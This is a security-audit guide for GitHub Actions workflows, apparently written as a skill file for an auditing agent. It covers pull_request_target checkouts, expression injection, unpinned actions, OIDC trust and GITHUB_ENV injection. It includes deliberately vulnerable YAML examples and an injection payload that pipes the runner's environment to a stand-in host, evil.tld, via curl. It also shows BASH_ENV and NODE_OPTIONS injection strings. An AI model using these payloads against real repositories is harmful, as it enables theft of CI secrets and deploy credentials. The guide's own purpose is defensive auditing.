---
name: github-actions
description: "GitHub Actions script injection, pull_request_target, unpinned SHAs, and OIDC. Use when auditing workflows."
---

# GitHub Actions & CI/CD Security Testing

Audit every `.github/workflows/*.yml`, `.github/workflows/*.yaml`, and `.github/actions/*/action.yml` inside a repository as privileged code execution infrastructure. Misconfigured CI workflows allow external contributors opening a Pull Request, issue, comment, branch name, or release tag to hijack privileged runners holding `secrets.*`, `contents: write` `GITHUB_TOKEN`, production deploy keys, or federated cloud OIDC roles.

Pair this skill with `tooling/opengrep` (`/opt/opengrep-rules/synapse/github-owned-action-not-pinned-to-commit-sha.yaml`) and `custom/dependency_cve_scanning`.

## Systematic CI Surface Enumeration

```bash
find /workspace/<repo>/.github -type f \( -name '*.yml' -o -name '*.yaml' \) 2>/dev/null
opengrep scan --config /opt/opengrep-rules/synapse --json /workspace/<repo>/.github
rg -n 'pull_request_target|workflow_run|\$\{\{\s*github\.event|permissions:|id-token:\s*write|contents:\s*write|actions/checkout|download-artifact|secrets\.' /workspace/<repo>/.github
```

## Critical Vulnerability Patterns

### 1. Privileged Trigger + Untrusted Code Checkout ("Pwn Request")

Unlike `pull_request` (which runs read-only without repository secrets), **`pull_request_target`** and **`workflow_run`** run in the base repository security context with access to **`secrets.*`** and **writable `GITHUB_TOKEN`**.

```yaml
# VULNERABLE PATTERN: Runs in base context WITH secrets, checks out attacker PR code, executes build!
on:
  pull_request_target:
jobs:
  verify:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}  # OR head.ref!
      - run: npm ci && npm test   # Executes attacker's package.json preinstall/test scripts with $GITHUB_TOKEN!
```

Also flag indirect execution chains cleanly:
- Checking out PR head ref and running `pytest`, `pip install -e .`, `Makefile`, `pre-commit`, `./scripts/*`, `cargo test`, `eslint` (custom plugins), or `go test`.
- **`workflow_run` Artifact Poisoning:** Workflow 1 (`pull_request`) writes an artifact (coverage report, build archive, JSON metadata); Workflow 2 (`workflow_run`, holding deploy secrets!) calls `actions/download-artifact` and `chmod +x`s, `source`s, `tar xvf`s (symlink slip!), or evaluates that untrusted PR artifact directly!

### 2. Expression Injection (`${{ github.event.* }}` Inside `run:` or `github-script`)

GitHub substitutes `${{ ... }}` **literally as raw text before passing the command string to bash/pwsh/JS** — single quotes or double quotes around `${{ ... }}` do **NOT** neutralize injection!

```yaml
# VULNERABLE: PR title `x"; env | curl -d @- https://evil.tld; #` runs arbitrary commands with CI secrets!
- name: Greet PR
  env:
    DEPLOY_KEY: ${{ secrets.DEPLOY_KEY }}
  run: |
    echo "Reviewing: ${{ github.event.pull_request.title }}"

# SAFE CONTROL: Bind untrusted expression via step env var FIRST, then quote "$ENV_VAR" in shell
- name: Greet PR safely
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: |
    printf '%s\n' "$PR_TITLE"
```

Untrusted attacker-writable event fields to audit everywhere inside `run:` blocks and `actions/github-script`:
- `github.event.issue.title`, `github.event.issue.body`
- `github.event.pull_request.title`, `github.event.pull_request.body`, `github.event.pull_request.head.ref`, `github.event.pull_request.head.label`
- `github.event.comment.body`, `github.event.review.body`, `github.event.review_comment.body`
- `github.event.discussion.title`, `github.event.discussion.body`
- `github.event.commits[*].message`, `github.event.commits[*].author.name`, `github.event.head_commit.message`, `github.head_ref`

Check `actions/github-script` `script:` blocks carefully: interpolating `${{ github.event.* }}` inside the JS string is **arbitrary JavaScript injection** inside the runner Node process (allowing `process.env` secret reads and `child_process.execSync`!) — safe code reads `context.payload.pull_request.title` via runtime JS objects!

### 3. Mutable Tag / Branch Action Pins & Supply-Chain Drift

Audit every `uses: owner/action@ref` entry:
- Mutable tags (`@v3`, `@v4`, `@main`, `@master`) allow upstream repo compromises or tag force-pushes to inject backdoors directly into privileged builds carrying signing keys (`PYPI_TOKEN`, `NPM_TOKEN`, AWS credentials).
- Prefer immutable 40-character commit SHA pins (`uses: owner/action@<40-char-sha> # v4.1.1`), especially for third-party community actions!
- *Calibration note:* Distinguish critical findings (privileged secret-bearing workflow running unpinned third-party action or `pull_request_target` execution) from low/hygiene recommendations on secretless read-only linter workflows (`analysis/severity_calibration`).

### 4. Over-Permissive `GITHUB_TOKEN`, Cloud OIDC Claims & Cache Poisoning

- **Missing Top-Level `permissions: read-all` / `permissions: {}`:** Legacy org/repo defaults may grant `contents: write`, `packages: write`, and `pull-requests: write` broadly across every job.
- **Over-Broad Cloud OIDC Trust (`id-token: write`):** Check Terraform/IAM docs or workflows calling `aws-actions/configure-aws-credentials` / GCP Workload Identity: if the cloud trust policy matches `repo:org/repo:*` instead of pinning `environment:production` or `ref:refs/heads/main`, any feature branch workflow can assume production admin roles!
- **Cache Poisoning (`actions/cache`):** Workflows triggered on PRs sharing cache-key namespaces (`restore-keys: build-`) with protected `main` release workflows let untrusted PR code poison dependency/build caches restored later during signed releases.
- **`GITHUB_ENV` / `GITHUB_PATH` Writing Untrusted Content:** Redirecting PR-derived strings (`>> "$GITHUB_ENV"`) injects `NODE_OPTIONS` / `LD_PRELOAD` / `BASH_ENV` into subsequent privileged steps!

## Evidence & Closure Discipline

For every workflow finding:
1. Quote the exact workflow file path, trigger (`on:`), permission/secret scope (`permissions:`, `secrets.*`, `id-token: write`), and vulnerable `file:line`.
2. Show the exact non-destructive payload/PR metadata trigger path (`head.ref` or PR title string -> expanded shell command) proving reachability.
3. Verify zero false positives (e.g., an event triggered strictly by `workflow_dispatch` restricted to maintainers without PR checkout has vastly narrower trust boundaries than an open-PR `pull_request_target`!).

## CI/CD Attack Matrix: Trigger -> Trust Boundary -> Impact

| Workflow Anti-Pattern | Reachable Attacker Principal | Immediate Post-Compromise Impact | Safe Remediation Pattern |
|---|---|---|---|
| `pull_request_target` + `actions/checkout` checking out `head.sha` | Any GitHub user opening a PR from a fork | Executes attacker `package.json`/Makefile/tests with `secrets.*` + writable `GITHUB_TOKEN` | Keep `pull_request` (unprivileged) for builds; split privileged comment/label steps cleanly into `workflow_run` without executing untrusted artifacts |
| `${{ github.event.pull_request.title }}` inside `run:` shell block | Any contributor creating issue, PR, comment, or branch | Direct bash/PowerShell command injection exfiltrating runner env secrets | Bind `${{ ... }}` into `env:` key FIRST, reference strictly as `"$ENV_VAR"` in bash |
| `workflow_run` downloading artifact (`download-artifact`) + `unzip`/`chmod +x`/`tar` | Fork PR uploader creating poisoned build/coverage artifact | Symlink zip-slip / Trojan script execution inside base-branch secret runner | Parse artifacts purely as static JSON/text using hardened non-exec tools, or validate cryptographic signatures |
| Mutable `@main` / `@v2` third-party `uses:` step with `secrets.*` | Compromised upstream action maintainer / hijacked release tag | Arbitrary JS/container step runs with workflow secrets & `GITHUB_TOKEN` | Pin external actions to exact 40-char commit SHA (`uses: owner/act@<sha> # v2.1.0`) |
| Over-broad `id-token: write` AWS/GCP OIDC trust policy (`repo:org/repo:*`) | Collaborator creating any non-protected branch | Assumes cloud IAM role (`sts:AssumeRoleWithWebIdentity`) bypassing `main` review | Restrict OIDC `StringLike`/`StringEquals` `sub` condition strictly to `environment:production` or `ref:refs/heads/main` |

## Self-Hosted Runner Escalation & Persistence Checks

When workflows declare `runs-on: self-hosted`:
1. **Shared Persistent Filesystem Across Jobs:** An untrusted fork PR allowed to execute on a self-hosted runner can drop persistent background beacons, modify local `/usr/local/bin` shims, poison shared `~/.docker/config.json`, or steal host IAM instance metadata (`169.254.169.254`) belonging to subsequent `main` release jobs!
2. Never recommend enabling `pull_request` / `pull_request_target` fork execution on persistent non-ephemeral self-hosted runners without ephemeral VM isolation + disabled IMDS.

## Verifying `github-script` Safety Offline

```javascript
// VULNERABLE: interpolates untrusted PR body straight into evaluated JavaScript syntax!
// script: `const body = "${{ github.event.pull_request.body }}";`

// SAFE CONTROL: read typed runtime object directly from GitHub Actions event payload
// script: |
//   const body = context.payload.pull_request.body;
```

Always inspect `permissions:` at **both** workflow root AND per-job level: remember adding ONE `permissions:` block at job scope implicitly resets omitted default scopes cleanly to `none` for that job, whereas omitting `permissions:` everywhere inherits repository-wide workflow token defaults!

## Reusable Workflows, Composite Actions & `GITHUB_ENV` Injection Checks

### 1. Unsafe `GITHUB_ENV` / `GITHUB_OUTPUT` Writes
Even without `${{ ... }}` direct `run:` shell interpolation, writing untrusted PR metadata or untrusted PR file contents into `GITHUB_ENV` injects arbitrary environment variables into **all** downstream steps of the same job:

```yaml
# VULNERABLE: Writing attacker-controlled file line/title into GITHUB_ENV injects BASH_ENV / NODE_OPTIONS!
- run: |
    echo "PR_BODY=$(jq -r .pull_request.title $GITHUB_EVENT_PATH)" >> "$GITHUB_ENV"

# SAFE: Avoid multi-line unvalidated writes; strip newlines cleanly or use GITHUB_OUTPUT single-line delimiters safely
```

Attack impact: Injecting multiline content containing `\nBASH_ENV=/tmp/pwn.sh` or `\nNODE_OPTIONS=--require /tmp/evil.js` causes the very next GitHub Action JavaScript or bash step (such as deploy/publish steps holding `secrets.*`!) to execute attacker code immediately!

### 2. Composite Actions (`action.yml`) & `inputs.*` Trust Confusion
Any local `.github/actions/<name>/action.yml` accepting **`${{ inputs.foo }}`** directly inside a `shell: bash` `run:` block carries identical command injection risks whenever a caller passes untrusted `github.event.*` values into `with: foo: ...`! Always bind `${{ inputs.foo }}` to an `env:` variable inside composite action steps as well.

### 3. Cloud OIDC Trust-Condition Audit Examples
Inspect Terraform/IAM role definitions referenced by `id-token: write` workflows:

```hcl
# VULNERABLE IAM OIDC Condition: Any branch / tag / unreviewed workflow in repo matches!
# "token.actions.githubusercontent.com:sub" = "repo:myorg/myrepo:*"

# SAFE CONDITION: Pinned strictly to protected production environment or release tag
# "token.actions.githubusercontent.com:sub" = "repo:myorg/myrepo:environment:production"
```

Always trace `on:` trigger reachability cleanly so low-privilege internal-only workflows aren't misclassified alongside external fork-triggerable workflows (`analysis/severity_calibration`).
